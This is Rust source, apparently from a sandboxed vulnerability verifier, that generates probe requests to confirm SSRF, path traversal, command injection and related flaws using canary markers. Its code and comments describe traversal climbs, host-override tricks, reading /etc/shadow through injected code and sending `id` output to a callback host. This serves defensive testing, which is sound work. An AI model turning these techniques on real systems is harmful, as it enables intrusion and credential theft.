//! The concrete requests a [`Probe`] turns into, and how a reproduction is recognized. Pure: the
//! sandbox ([`super::sandbox`]) sends these and reports back what it observed, and
//! [`reproduced`] decides. A payload only ever makes a benign, self-identifying signal — derive a
//! value through the sink's interpreter, read a planted marker file, write a marker file, or call a
//! marker service — so a hit is unambiguous and leaves nothing behind but the marker.

use super::nested;
use super::page_input::{self, PageInput};
use super::plan::{DocEnvelope, Entry, Envelope, Method, Probe, ProtoPollution, TextWrap, Through};
use super::test_content::percent_decoded;
use jss_core::VulnClass;
use jss_core::loose_check::{Asks, LooseCheck, Place};

/// The harmless value every non-payload envelope member is filled with, so a handler's early
/// presence guard (`!obj.from`) passes while the proof still rides the one payload-bearing member.
const ENVELOPE_PLACEHOLDER: &str = "jsspector";
pub(super) const NOSQL_OPERATOR_PLACEHOLDER: &str = "__jsspector_nosql_operator__";

/// The network alias the sandbox gives the marker service. An outbound request aimed here reaches
/// the marker; kept in one place so the host-only SSRF payload and [`Canary::service_url`] agree.
pub const MARKER_HOST: &str = "jss-marker";

/// Extensions commonly appended to a tainted file path before the read, plus the empty string for
/// the raw name. The canary is planted under each so a traversal through a handler that appends one
/// of these still reads the token. Not tied to any one target: these are the ordinary extensions a
/// content/download handler suffixes. `.gz` covers the widespread precompressed-asset pattern, where
/// a handler serves `<name>.gz` when a client asks for the bare `<name>` (`express-static-gzip`,
/// webpack `.gz` emits, `nginx gzip_static`): the request names the bare file and the handler appends
/// `.gz`, so the canary must exist under `.gz` for either read oracle to observe the found branch.
pub const PLANTED_SUFFIXES: &[&str] = &[
    "", ".md", ".json", ".html", ".htm", ".txt", ".js", ".yml", ".yaml", ".xml", ".csv", ".gz",
];

/// Extensions accepted by common audio-serving handlers. Kept out of [`PLANTED_SUFFIXES`] so they
/// do not expand the generic traversal matrix (notably finite-budget MCP probes); they are used only
/// by the HTTP absolute-path oracle whose guard shape they satisfy.
pub const PLANTED_MEDIA_SUFFIXES: &[&str] =
    &[".wav", ".mp3", ".flac", ".aif", ".aiff", ".m4a", ".aac"];

/// The name of the canary *directory* planted for a traversal whose sink appends a fixed segment
/// after the tainted input (`path.join(base, id, 'session.json')`): the token file is written at
/// `<dir>/<appended-suffix>`, and the payload climbs to the directory so the handler's own appended
/// segment completes the path. Kept distinct from [`Canary::planted_file`] so the two never clash.
pub const PLANTED_DIR: &str = "jss-canary-read.d";

/// The name of the valid *image* canary planted beside the text canary. A read sink that does not
/// echo the file but re-encodes it (an image/asset pipeline — `satori`, `sharp`, `resvg`) never
/// reflects the token, and a text canary makes its found-branch error just like a missing path, so
/// the differential read oracle would see no difference. A real image makes the found-branch render
/// (a success response) while a missing path still errors, keeping the found/not-found branches
/// observably distinct. Kept distinct from the text canary so the two never clash.
pub const PLANTED_IMAGE: &str = "jss-canary-img";

/// A minimal valid 1×1 PNG planted at [`Canary::planted_image_file`].
/// Deliberately token-independent, like the text canary's path: the differential oracle
/// (found-branch renders, not-found-branch errors), not any reflected content, is the proof.
pub const PLANTED_IMAGE_PNG: &[u8] = &[
    0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
    0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x08, 0x06, 0x00, 0x00, 0x00, 0x1f, 0x15, 0xc4,
    0x89, 0x00, 0x00, 0x00, 0x0b, 0x49, 0x44, 0x41, 0x54, 0x78, 0xda, 0x63, 0xfc, 0xcf, 0xc0, 0x50,
    0x0f, 0x00, 0x04, 0x85, 0x01, 0x80, 0x84, 0xa9, 0x8c, 0x21, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45,
    0x4e, 0x44, 0xae, 0x42, 0x60, 0x82,
];

/// A file-name ending (or none) that can neither leave its folder nor end a quoted shell word.
fn safe_file_ending(ending: &str) -> bool {
    ending.len() <= 64
        && ending
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-' | b'.'))
}

/// A per-run marker. Everything a payload does is tagged with `token`, so a reproduction is told
/// from the app's normal behavior by the token alone.
#[derive(Debug, Clone)]
pub struct Canary {
    pub token: String,
    callback_host: Option<String>,
    marker_host: Option<String>,
}

impl Canary {
    pub fn new(token: String) -> Self {
        Self {
            token,
            callback_host: None,
            marker_host: None,
        }
    }

    /// Use a registered public callback host while the target remains on the isolated verifier
    /// network. The host must be a short-lived Satori callback token, never an arbitrary URL.
    pub fn with_callback_host(mut self, host: Option<String>) -> Self {
        self.callback_host = host;
        self
    }

    pub fn with_marker_host(mut self, host: Option<String>) -> Self {
        self.marker_host = host;
        self
    }

    /// Human-readable contents for planted read fixtures. The random token remains part of the
    /// value so a response can only satisfy this run's proof, while the `CANARY` prefix makes the
    /// copied PoC output self-explanatory to a maintainer.
    pub fn planted_text(&self) -> String {
        format!("CANARY {}", self.token)
    }

    /// The same readable marker encoded as a JSON string, since many `.json` endpoints parse the
    /// fixture before returning it.
    pub fn planted_json_string(&self) -> String {
        format!("\"{}\"", self.planted_text())
    }

    pub fn marker_host(&self) -> &str {
        self.marker_host
            .as_deref()
            .or(self.callback_host.as_deref())
            .unwrap_or(MARKER_HOST)
    }

    /// Public Satori callbacks only accept TLS, while the isolated marker also exposes plain HTTP.
    /// Keep that transport choice beside the host so every out-of-band payload uses the same origin.
    pub fn marker_scheme(&self) -> &str {
        if self.marker_host.is_none() && self.callback_host.is_some() {
            "https"
        } else {
            "http"
        }
    }

    /// A per-run host outside the app that no resolver answers (`.invalid`): where a redirect or a
    /// cross-origin page the proof names comes from or goes to.
    pub fn foreign_host(&self) -> String {
        format!(
            "{}.{}",
            self.token.to_ascii_lowercase(),
            super::sandbox::FOREIGN_HOST
        )
    }

    pub fn callback_host(&self) -> Option<&str> {
        self.callback_host.as_deref()
    }

    /// The file planted in the image for a read to find, holding the secret token. Its path is
    /// deliberately independent of the token: an endpoint that merely reflects the requested
    /// URL must never satisfy the read proof.
    pub fn planted_file(&self) -> String {
        "/tmp/jss-canary-read".to_owned()
    }

    /// Every path the canary is planted at: the bare file and one per extension a handler commonly
    /// appends to a tainted path before the read (`input + '.md'`, `input + '.json'`). The payload
    /// always asks for the bare name; a handler that appends a known extension then reads
    /// `<canary><ext>`, which holds the same token, so a genuine traversal still proves itself.
    pub fn planted_files(&self) -> Vec<String> {
        let base = self.planted_file();
        PLANTED_SUFFIXES
            .iter()
            .chain(PLANTED_MEDIA_SUFFIXES)
            .map(|suffix| format!("{base}{suffix}"))
            .collect()
    }

    /// The valid-image canary's path. Planted beside the text canary so a read sink that re-encodes
    /// the file (rather than echoing it) has an observably successful found-branch; see
    /// [`PLANTED_IMAGE`]. Independent of the token, like [`Canary::planted_file`].
    pub fn planted_image_file(&self) -> String {
        format!("/tmp/{PLANTED_IMAGE}")
    }

    /// The directory the sandbox plants for a traversal whose sink appends a fixed segment after the
    /// tainted input: the token file lives at `<planted_dir>/<suffix>`, and the payload climbs here.
    pub fn planted_dir(&self) -> String {
        format!("/tmp/{PLANTED_DIR}")
    }

    /// Whether `path` is one of this verifier's own marker files: the text or the image canary, bare
    /// or with whatever ending a handler appends to it (`.log`, `.min.map`). [`PLANTED_SUFFIXES`] are
    /// only the endings planted ahead of time; the planner reads others from the handler's source.
    /// The ending must stay in the marker's own folder and be safe in a quoted shell word, and the
    /// canary *directory*, whose name also starts like the text canary, is not a file.
    pub fn is_marker_file(&self, path: &str) -> bool {
        path != self.planted_dir()
            && (self.is_marker_image(path)
                || path
                    .strip_prefix(&self.planted_file())
                    .is_some_and(safe_file_ending))
    }

    /// Whether `path` is the image canary, bare or with an ending: it holds a real image there too.
    fn is_marker_image(&self, path: &str) -> bool {
        path.strip_prefix(&self.planted_image_file())
            .is_some_and(safe_file_ending)
    }

    /// Whether the app starts with this marker file in place.
    pub fn is_planted_at_start(&self, path: &str) -> bool {
        path == self.planted_image_file() || self.planted_files().iter().any(|file| file == path)
    }

    /// What the read oracle's fixture at `path` holds, or `None` for a path that is not one of this
    /// verifier's own: a marker file ([`Self::is_marker_file`]), or a file below the canary directory.
    pub fn fixture_contents(&self, path: &str) -> Option<Vec<u8>> {
        if self.is_marker_image(path) {
            return Some(PLANTED_IMAGE_PNG.to_vec());
        }
        if self.is_marker_file(path) {
            return Some(self.planted_json_string().into_bytes());
        }
        let below = path.strip_prefix(&format!("{}/", self.planted_dir()))?;
        let safe = below.len() <= 256
            && below.split('/').all(|part| {
                !part.is_empty()
                    && part != "."
                    && part != ".."
                    && part.bytes().all(|byte| {
                        byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-' | b'.')
                    })
            });
        safe.then(|| self.planted_dir_document().into_bytes())
    }

    /// Whether the planted file can lie where an app looks that puts `name` behind the value.
    pub fn lies_before(&self, name: &str) -> bool {
        let value = match name.starts_with('/') {
            true => self.planted_dir(),
            false => self.planted_file(),
        };
        self.fixture_contents(&format!("{value}{name}")).is_some()
    }

    /// The JSON document planted at `<planted_dir>/<suffix>`: the token under common field names a
    /// handler might reflect, so it surfaces whether the sink echoes the bytes raw or parses the
    /// file and renders one of its fields. The content is always valid JSON (survives a `JSON.parse`)
    /// and every value uses the human-readable `CANARY <token>` form shown in the exported PoC.
    pub fn planted_dir_document(&self) -> String {
        let marker = self.planted_text();
        let fields = [
            "id", "name", "title", "value", "data", "content", "message", "text",
        ];
        let body = fields
            .iter()
            .map(|field| format!("\"{field}\":\"{marker}\""))
            .collect::<Vec<_>>()
            .join(",");
        format!("{{{body}}}")
    }

    /// The file a write-payload is asked to create, tagged with the probe's `nonce` so one
    /// probe's hit never confirms another's.
    pub fn written_file(&self, nonce: u32) -> String {
        format!("/tmp/jss-hit-{}-{nonce}", self.token)
    }

    /// The token a request-payload carries to the marker service for this probe.
    pub fn service_token(&self, nonce: u32) -> String {
        format!("{}-{nonce}", self.token)
    }

    /// A token used only as an entry name inside a planted directory. Keeping it distinct from the
    /// generic file-content token prevents a different read sink in the same verifier session from
    /// satisfying a directory-listing probe merely by returning the shared canary document.
    pub fn listing_token(&self, nonce: u32) -> String {
        format!("{}-listing-{nonce}", self.token)
    }

    /// Which look at the app the entry name `token` belongs to, when it is one of the first `newest`.
    /// A finding is looked at a second time, under another number, and the request of the first proof
    /// is the one that is replayed for a fix.
    pub fn listing_nonce(&self, token: &str, newest: u32) -> Option<u32> {
        (0..=newest)
            .rev()
            .find(|nonce| token == self.listing_token(*nonce))
    }

    /// The marker service URL a request-payload is aimed at, carrying the probe's token in its
    /// path. The sandbox runs the service on the app's private network under `jss-marker`.
    pub fn service_url(&self, nonce: u32) -> String {
        self.service_url_for_token(&self.service_token(nonce))
    }

    pub fn service_url_for_token(&self, token: &str) -> String {
        format!(
            "{}://{}/{}",
            self.marker_scheme(),
            self.marker_host(),
            token
        )
    }

    /// A DNS spelling of the local marker for handlers that reject literal loopback addresses
    /// without resolving hostnames before the outbound request. `lvh.me` resolves only to
    /// 127.0.0.1; the marker itself remains bound to loopback. Docker sessions use their private
    /// `jss-marker` alias directly and need no alternate spelling.
    fn local_dns_service_url_for_token(&self, token: &str) -> Option<String> {
        let (host, port) = self.marker_host().rsplit_once(':')?;
        (host == "0x7f000001" && port.parse::<u16>().is_ok())
            .then(|| format!("http://lvh.me:{port}/{token}"))
    }

    fn public_service_url_for_token(&self, token: &str) -> Option<String> {
        self.callback_host
            .as_deref()
            .map(|host| format!("https://{host}/{token}"))
    }
}

/// Which interpreter must have evaluated a derived response value. The expected value is never sent
/// in the request: only its two factors are, so reflecting the payload cannot satisfy the oracle.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ComputedResponseKind {
    ShellArithmetic,
    JavaScriptArithmetic,
    /// An expression a template engine evaluated (`<%= a*b %>`, `{{a*b}}`, `#{a*b}`).
    TemplateExpression,
}

/// How a hit is observed, in the response or through an independent sandbox side effect.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Signal {
    /// The token appears in the HTTP response body (a planted file was read back).
    InResponse,
    /// Known file contents appear in the response body. Used only inside the disposable Linux
    /// verifier container to prove a traversal can read outside the application tree.
    ResponseContains(String),
    /// A disposable verifier-container file was read through injected JavaScript, base64-encoded
    /// by the target process, and returned in the HTTP response. The report command extracts and
    /// decodes only that contiguous value, so its stdout is the file rather than the surrounding
    /// application page. `/etc/shadow` is tried first and `/etc/passwd` is the non-root fallback.
    Base64FileRead {
        path: String,
        encoded_prefix: String,
        decoded_prefix: String,
    },
    /// The response contains a per-run value that only the named interpreter can derive from the
    /// arithmetic expression carried by the request. The result itself is absent from the request,
    /// and the sandbox also sends a harmless control through the same route.
    ComputedResponse {
        expected: String,
        kind: ComputedResponseKind,
    },
    /// A file at this path now exists in the app container (a write-payload ran).
    FileWritten(String),
    /// The marker service was reached carrying this token (a request-payload ran). The sandbox
    /// looks for it in the service's log.
    ServiceReached(String),
    /// A blind command injection ran the read-only `id` OS command and transported its stdout to
    /// the isolated marker under this token. The sandbox accepts the signal only when the newly
    /// recorded callback contains a decoded Linux identity (`uid=... gid=...`), so a bare callback
    /// or reflected token cannot satisfy the oracle.
    CommandOutputReached(String),
    /// The application answered only after `min_ms` milliseconds (or not within the driver's
    /// timeout) for a pattern ending in this per-run `literal`, answered the literal alone at once,
    /// and was slow again on a repeat: the pattern's backtracking blocked its event loop.
    SlowResponse { min_ms: u64, literal: String },
    /// The route answered a method name every object inherits (`constructor`, `toString`)
    /// differently from two per-run names the object does not have, which it answered alike:
    /// the name reached the object's prototype chain, past any allowlist.
    InheritedMember { absent: [String; 2] },
    /// A write's response showed a field the route does not mean its client to set (`role`,
    /// `isAdmin`) holding the value the request sent, while a field no model has (`unknown`,
    /// per run) was dropped: the response is the stored record, not an echo of the request.
    PersistedFields { unknown: String },
    /// An upload named `name` (an `.html` or `.svg` the request chose) came back from the app's
    /// own origin as a page or an image a browser renders, carrying `marker`.
    ServedUpload { name: String, marker: String },
    /// This token, which the run forged, got past the route's check, while the same request without
    /// a token, and with the token signed wrongly in its place, were refused.
    ForgedTokenAccepted(Box<super::forging::Token>),
    /// The response granted this per-run foreign origin (`Access-Control-Allow-Origin` echoed it
    /// exactly) together with `Access-Control-Allow-Credentials: true`: a page there reads it
    /// with the user's cookies.
    CrossOriginCredentialed(String),
    /// The response redirected (a 3xx with a `Location`) to this per-run host outside the app,
    /// resolved the way a browser resolves the header (`//host`, `/\host` and `https://host`
    /// all leave the app).
    RedirectsTo(String),
}

impl Signal {
    /// Fixed response text this signal expects, when a harmless same-route control must establish
    /// that the text is not part of the endpoint's normal response.
    pub fn expected_response_text(&self) -> Option<&str> {
        match self {
            Self::ResponseContains(expected) | Self::ComputedResponse { expected, .. } => {
                Some(expected)
            }
            Self::Base64FileRead { encoded_prefix, .. } => Some(encoded_prefix),
            _ => None,
        }
    }

    pub fn service_token(&self) -> Option<&str> {
        match self {
            Self::ServiceReached(token) | Self::CommandOutputReached(token) => Some(token),
            _ => None,
        }
    }
}

/// One request to send: the verb, the path (query already appended), optional JSON body, extra
/// headers, and the signal that would confirm it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Attempt {
    pub verb: &'static str,
    pub target: String,
    pub body: Option<String>,
    pub headers: Vec<(String, String)>,
    pub signal: Signal,
}

/// Puts each payload into the literal text the handler's pattern asks for around its input. A URL
/// is often requested exactly as it was sent, though: a pattern that reads parts out of it for
/// something else (`url.match(/videos\.example\/(\w+)/)` for one platform's API, `fetch(url)` for
/// all the rest) asks nothing of the value that is fetched, and inside that text it is no URL any
/// more. For a request forgery the bare values therefore follow the wrapped ones: after them, so
/// that a handler which does cut its URL out of that text gets the same requests first.
fn wrap_payloads(wrap: &TextWrap, class: VulnClass, payloads: &mut Vec<(String, Signal)>) {
    let bare = (class == VulnClass::Ssrf).then(|| payloads.clone());
    for (value, _) in payloads.iter_mut() {
        *value = format!("{}{value}{}", wrap.prefix, wrap.suffix);
    }
    payloads.extend(bare.into_iter().flatten());
}

/// Every request worth sending for a probe. Several payloads per finding (an unknown directory
/// depth, URL-encoded separators, different metacharacters), each self-contained.
pub fn attempts(probe: &Probe, canary: &Canary, nonce: u32) -> Vec<Attempt> {
    attempts_preferred(probe, canary, nonce, None)
}

/// The ordinary bounded request matrix, with an optional anonymous proof-family preference learned
/// from an earlier verified exploit. The preference changes only ordering; every fallback remains.
pub fn attempts_preferred(
    probe: &Probe,
    canary: &Canary,
    nonce: u32,
    preferred_profile: Option<&str>,
) -> Vec<Attempt> {
    attempts_preferred_with_effect(probe, canary, nonce, preferred_profile).0
}

/// [`attempts_preferred`], plus whether the preference actually changed the native order.  The
/// verifier records this bit so a recipe receives credit only when it accelerated the successful
/// proof, rather than merely naming the family an already-first attempt happened to use.
pub(super) fn attempts_preferred_with_effect(
    probe: &Probe,
    canary: &Canary,
    nonce: u32,
    preferred_profile: Option<&str>,
) -> (Vec<Attempt>, bool) {
    let verb = probe.method.verb(&probe.entry);
    // A directory-listing traversal proves itself by a planted file name surfacing in the returned
    // listing, not by file content, so it needs its own climbing payloads: the tainted parameter
    // climbs to the planted canary directory and the handler's appended sibling (an enum value the
    // handler accepts) completes the path to a real planted subdirectory. These lead the request
    // list. They deliberately do not fall back to the content-oracle payloads below: a full scan can
    // exercise several sinks in one app session, and content planted for a different read sink must
    // never verify this directory-listing sink.
    let dir_attempts = directory_listing_attempts(probe, canary, nonce);
    if probe.class == VulnClass::PathTraversal && probe.lists_dir {
        return (dir_attempts, false);
    }
    if probe.class == VulnClass::MassAssignment {
        return (mass_assignment_attempts(probe, canary, verb), false);
    }
    if probe.class == VulnClass::UnrestrictedUpload {
        return (upload_attempts(probe, canary, verb), false);
    }
    if probe.class == VulnClass::JwtForgery {
        return (forged_token_attempts(probe, canary, verb), false);
    }
    let mut payloads = payloads(probe, canary, nonce);
    // A traversal sink that appends a fixed segment after the tainted input reads
    // `<tainted-dir>/<suffix>`, never the tainted value itself. Climb to a planted canary
    // directory so the handler's own appended segment completes the path to the token file.
    if probe.class == VulnClass::PathTraversal && probe.read_suffix.is_some() {
        let dir = canary.planted_dir();
        let dir = dir.trim_start_matches('/');
        for depth in [1usize, 3, 6, 8, 10, 12] {
            payloads.push((format!("{}{dir}", "../".repeat(depth)), Signal::InResponse));
        }
    }
    // The handler decodes its input as a base64-encoded JSON envelope and uses one member of it, so
    // the raw payload never reaches the sink on its own. Pack each payload into that envelope — under
    // the member that reaches the sink, with the other members the handler requires present — so the
    // decoded object carries the payload exactly where the sink reads it.
    if let Some(env) = &probe.envelope {
        for (value, _) in payloads.iter_mut() {
            *value = envelope_encode(env, value);
        }
    }
    // The tainted body field is a structured document a parse function turns into an object before
    // the sink reads one of its members, so the raw payload never reaches the sink on its own. Wrap
    // each payload into that document — under the JSON key that maps to the sink member, inside the
    // literal scaffold the parse function's extraction requires, with the other members the handler
    // reads filled by a placeholder so a presence/validity guard passes.
    if let Some(doc) = &probe.doc_envelope {
        for (value, _) in payloads.iter_mut() {
            *value = doc_encode(doc, value);
        }
    }
    // The handler requires a literal delimiter immediately around the tainted value itself before
    // it reaches the sink (a hand-rolled wrap convention; see [`super::plan::TextWrap`]).
    if let Some(wrap) = &probe.text_wrap {
        wrap_payloads(wrap, probe.class, &mut payloads);
    }
    // The handler base64-decodes its tainted input into a raw string the sink consumes directly
    // (`eval(Buffer.from(c, 'base64').toString())`), so the raw payload never reaches the sink as
    // itself. Base64-encode each payload in the alphabet the handler decodes, so the decode
    // reconstructs the exact payload the sink evaluates. Mutually exclusive with the envelope case,
    // which already base64-encodes its packed object.
    if let Some(url_safe) = probe.decode_base64 {
        for (value, _) in payloads.iter_mut() {
            *value = base64(value.as_bytes(), url_safe);
        }
    }
    let mut rest: Vec<Attempt> = payloads
        .into_iter()
        .flat_map(|(value, signal)| {
            if let Some(document) = uploaded(probe) {
                // The payload is what the file holds.
                let fields = document.fields.iter();
                return fields
                    .map(|field| {
                        let mut probe = probe.clone();
                        probe.entry = Entry::Body(Some(field.clone()));
                        place(&probe, verb, &value, signal.clone())
                    })
                    .collect();
            }
            if probe.class == VulnClass::Xxe && probe.entry == Entry::Body(None) {
                return xml_body_attempts(probe, verb, &value, &signal);
            }
            if let Entry::Header(name) = &probe.entry
                && probe.class == VulnClass::Ssrf
            {
                // A tainted header that reaches an outbound request has two shapes: the whole
                // value is the URL (`fetch(req.headers['x'])`), or the value is only the
                // destination host of a fixed-scheme/port request (`http.request({ host })`). Send
                // both — the full marker URL as the header, and, as a host, the marker alias with
                // the probe token in the route path the handler forwards onward. Either one that
                // lands at the marker confirms the SSRF.
                let as_url = place(probe, verb, &value, signal.clone());
                let token = canary.service_token(nonce);
                let mut host_headers = vec![(name.clone(), canary.marker_host().to_owned())];
                host_headers.extend(sibling_headers(probe, name));
                let as_host = Attempt {
                    verb,
                    target: route_with_token(&probe.path, &token, &probe.path_fillers),
                    body: None,
                    headers: host_headers,
                    signal: Signal::ServiceReached(token),
                };
                return vec![as_url, as_host];
            }
            if let Entry::PathParam(name) = &probe.entry
                && value.contains('/')
            {
                // A route parameter usually matches one path segment (`/media/:url`), so a value
                // with a literal `/` never reaches the handler. Send it also as one segment, `/`
                // percent-encoded; the router decodes it back before the handler reads it. The
                // literal form stays first for multi-segment (wildcard) parameters.
                let attempt = place(probe, verb, &value, signal);
                let segment = attempt.target_with(
                    name,
                    &probe.path,
                    &encode_segment(&value),
                    &probe.path_fillers,
                );
                return vec![
                    attempt.clone(),
                    Attempt {
                        target: segment,
                        ..attempt
                    },
                ];
            }
            if probe.entry == Entry::Url && probe.class == VulnClass::Ssrf {
                // An upgrade entry (`server.on('upgrade', ...)`) forwards the request URL too, but
                // reaches only through an HTTP upgrade request, and often only for paths it
                // recognizes. Send the marker URL as an absolute-form upgrade target: bare, and
                // under each gate path the handler accepts, with the token carried onward either as
                // a sub-path (for `startsWith` gates) or in the query (for exact-match gates).
                if probe.method.is_upgrade() {
                    let token = canary.service_token(nonce);
                    let headers = vec![
                        ("Connection".to_owned(), "Upgrade".to_owned()),
                        ("Upgrade".to_owned(), "websocket".to_owned()),
                    ];
                    let upgrade = |target: String| Attempt {
                        verb,
                        target,
                        body: None,
                        headers: headers.clone(),
                        signal: signal.clone(),
                    };
                    let mut out = vec![upgrade(value.clone())];
                    for gate in &probe.gate_paths {
                        let gate = gate.trim_end_matches('/');
                        out.push(upgrade(format!(
                            "{}://{}{gate}/{token}",
                            canary.marker_scheme(),
                            canary.marker_host()
                        )));
                        out.push(upgrade(format!(
                            "{}://{}{gate}?jss={token}",
                            canary.marker_scheme(),
                            canary.marker_host()
                        )));
                    }
                    return out;
                }
                // The request target itself reaches an outbound request
                // (`new URL(req.url, base)`, a forward proxy). HTTP lets a client send it in
                // absolute form (`GET http://host/path HTTP/1.1`, RFC 9112 §3.2.2), and a URL
                // resolved against a base then keeps the client's host. Send the marker URL that
                // way too; the path form stays first for a handler that appends the path to a
                // URL of its own.
                let as_path = place(probe, verb, &value, signal.clone());
                // A middleware mounted at a path prefix (`app.use('/mcp', ...)`) runs only for
                // requests whose path begins with that prefix, and resolves the *original* URL
                // (prefix included) against its base. An absolute-form or protocol-relative target
                // overrides the host, but the router dispatches on the target's *path*, so the
                // request reaches the handler only while that path still starts with the mount
                // prefix. Carry the prefix ahead of the marker's token path so the host-override
                // request both routes to the handler and lands at the marker. A non-mount entry
                // leaves the marker URL unchanged.
                let host_override = mount_marker_url(&value, probe);
                let absolute = Attempt {
                    target: host_override.clone(),
                    ..as_path.clone()
                };
                // `Entry::Url` means the raw request target itself is the tainted value. Try the
                // RFC absolute form first: it is the direct host-override primitive and avoids an
                // out-of-band callback wait on the path-shaped fallback in the common forward-proxy
                // case.
                let mut out = Vec::new();
                // Parsed-query forwarding is a more specific plan than treating the whole request
                // target as a proxy URL. Try mined route/parameter placements first: monolithic
                // routers can make a wrong branch wait on its own outbound timeout, so leading with
                // the source-derived branch turns minutes of wildcard fallbacks into one request.
                let mut gates: Vec<&str> = probe.gate_paths.iter().map(String::as_str).collect();
                if !probe.path.is_empty() && !gates.contains(&probe.path.as_str()) {
                    gates.push(probe.path.as_str());
                }
                // Keep the likely carrier fixed while walking the dispatch paths. If the first
                // parameter is `url`, this reaches `/api/image?url=...` before spending requests on
                // every unrelated field under the first route. This is the same relevance order
                // used by `url_query_targets` for the other URL-sourced vulnerability classes.
                let mut query_fallbacks = Vec::new();
                for param in &probe.url_query_params {
                    for gate in &gates {
                        // The handler may require the other query parameters present and valid before
                        // the sink (`if (!url || !type)`, `FILTERS[type]`); carry each sibling with the
                        // value its guard accepts so the payload-bearing request reaches the sink.
                        let minimal = format!("{gate}?{}={}", encode(param), encode(&value));
                        out.push(Attempt {
                            verb,
                            target: minimal.clone(),
                            body: None,
                            headers: Vec::new(),
                            signal: signal.clone(),
                        });
                        let mut filled = minimal.clone();
                        for (sib, sib_value) in &probe.siblings {
                            if sib != param {
                                filled = format!("{filled}&{}={}", encode(sib), encode(sib_value));
                            }
                        }
                        if filled != minimal {
                            query_fallbacks.push(Attempt {
                                verb,
                                target: filled,
                                body: None,
                                headers: Vec::new(),
                                signal: signal.clone(),
                            });
                        }
                    }
                }
                // A minimal request yields an auditable PoC when the selected branch needs no other
                // input. Only after every high-confidence route has been tried do we add the broad
                // source-mined fillers, preserving coverage for handlers with real preconditions
                // without polluting the common reproduction command.
                out.extend(query_fallbacks);
                out.extend([absolute, as_path]);
                // A handler that resolves only the request *path* against a fixed base
                // (`new URL(url.pathname, base)`, a path-prefixing proxy) keeps the base's host for an
                // ordinary path, but a protocol-relative path (`//host/..`, RFC 3986 §4.2 network-path
                // reference) overrides it: the resolved URL takes the attacker's host while inheriting
                // the base's scheme. Send the marker host that way so a path-only proxy still lands at
                // the marker. Carries the probe token so its hit is told from any other request.
                if let Some((_, authority_and_path)) = host_override.split_once("://") {
                    out.push(Attempt {
                        verb,
                        target: format!("//{authority_and_path}"),
                        body: None,
                        headers: Vec::new(),
                        signal: signal.clone(),
                    });
                }
                return out;
            }
            if probe.entry == Entry::Url
                && matches!(
                    probe.class,
                    VulnClass::PathTraversal
                        | VulnClass::CommandInjection
                        | VulnClass::CodeInjection
                )
            {
                // The request URL is parsed and the tainted value is read from one of its query
                // parameters (`const u = new URL(req.url); const owner = u.searchParams.get('owner')`,
                // `const p = Object.fromEntries(u.searchParams); readFile(p.file)`), so the payload
                // never reaches the sink as the request path. Try the mined parameters first, in
                // relevance order, across every dispatch path; retain the raw path form as a fallback
                // after those higher-confidence placements.
                let mut out = Vec::new();
                for (gate, param) in url_query_targets(probe) {
                    out.push(Attempt {
                        verb,
                        target: format!("{gate}?{}={}", encode(&param), encode(&value)),
                        body: None,
                        headers: Vec::new(),
                        signal: signal.clone(),
                    });
                }
                out.push(place(probe, verb, &value, signal.clone()));
                // A handler that reads the *whole* query string off the raw request URL
                // (`const q = req.url.split('?')[1]`) never parses named parameters, so the payload is
                // the raw query string itself, under each path the handler dispatches on. The raw target
                // is sent verbatim (no percent-encoding, since the handler does not decode it), so only a
                // space/control-free payload can ride it; command injection reads the query inside a
                // shell, so a space-free payload still runs.
                if matches!(
                    probe.class,
                    VulnClass::CommandInjection | VulnClass::CodeInjection
                ) && client_safe_target(&value)
                {
                    for gate in url_raw_gates(probe) {
                        out.push(Attempt {
                            verb,
                            target: format!("{gate}?{value}"),
                            body: None,
                            headers: Vec::new(),
                            signal: signal.clone(),
                        });
                    }
                }
                return out;
            }
            if probe.class == VulnClass::Ssrf && !probe.query_dispatch.is_empty() {
                // A coarse `req.query` SSRF dispatcher: the handler reaches the request sink only inside
                // the branch its selector chooses, where it reads the outbound host from another query
                // member. Send the marker URL in each such member with the branch's selector carried,
                // under each gate path (plus the entry's own route), so the request takes the branch that
                // reaches the sink. The plain placement stays first; a wrong pairing simply does not
                // reproduce.
                let mut out = vec![place(probe, verb, &value, signal.clone())];
                let mut gates: Vec<String> = probe.gate_paths.clone();
                if !probe.path.contains('{') && !gates.contains(&probe.path) {
                    gates.push(probe.path.clone());
                }
                for disp in &probe.query_dispatch {
                    for gate in &gates {
                        for param in &disp.params {
                            let target = format!(
                                "{gate}?{}={}&{}={}",
                                encode(&disp.selector),
                                encode(&disp.value),
                                encode(param),
                                encode(&value),
                            );
                            out.push(Attempt {
                                verb,
                                target,
                                body: None,
                                headers: Vec::new(),
                                signal: signal.clone(),
                            });
                        }
                    }
                }
                return out;
            }
            if !matches!(probe.entry, Entry::Body(None)) {
                return vec![place(probe, verb, &value, signal)];
            }
            let mut entries = vec![Entry::Body(None)];
            entries.extend(
                body_fields(probe.class)
                    .iter()
                    .map(|field| Entry::Body(Some((*field).to_owned()))),
            );
            entries
                .into_iter()
                .flat_map(|entry| {
                    let mut candidate = probe.clone();
                    candidate.entry = entry.clone();
                    let attempt = place(&candidate, verb, &value, signal.clone());
                    let mut variants = vec![attempt.clone()];
                    if probe.class == VulnClass::Ssrf
                        && matches!(entry, Entry::Body(Some(ref field)) if field == "url")
                    {
                        variants.push(Attempt {
                            body: Some(json_object_with_field(
                                "url",
                                &value,
                                "filepath",
                                "jsspector-placeholder",
                            )),
                            ..attempt
                        });
                    }
                    variants
                })
                .collect()
        })
        .collect();
    let original = preferred_profile.map(|_| rest.clone());
    if let Some(profile) = preferred_profile {
        rest.sort_by_key(|attempt| attempt_profile(probe, attempt, canary) != Some(profile));
    }
    let reordered = original.is_some_and(|original| original != rest);
    (rest, reordered)
}

/// The anonymous family of the exact concrete request that was sent.  SSRF variants all share the
/// same callback signal, so their profile is derived from the request itself: direct private marker,
/// loopback DNS spelling, public callback, or an allowlist bypass.  No URL, token or response data is
/// returned or persisted.
pub fn attempt_profile(probe: &Probe, attempt: &Attempt, canary: &Canary) -> Option<&'static str> {
    match &attempt.signal {
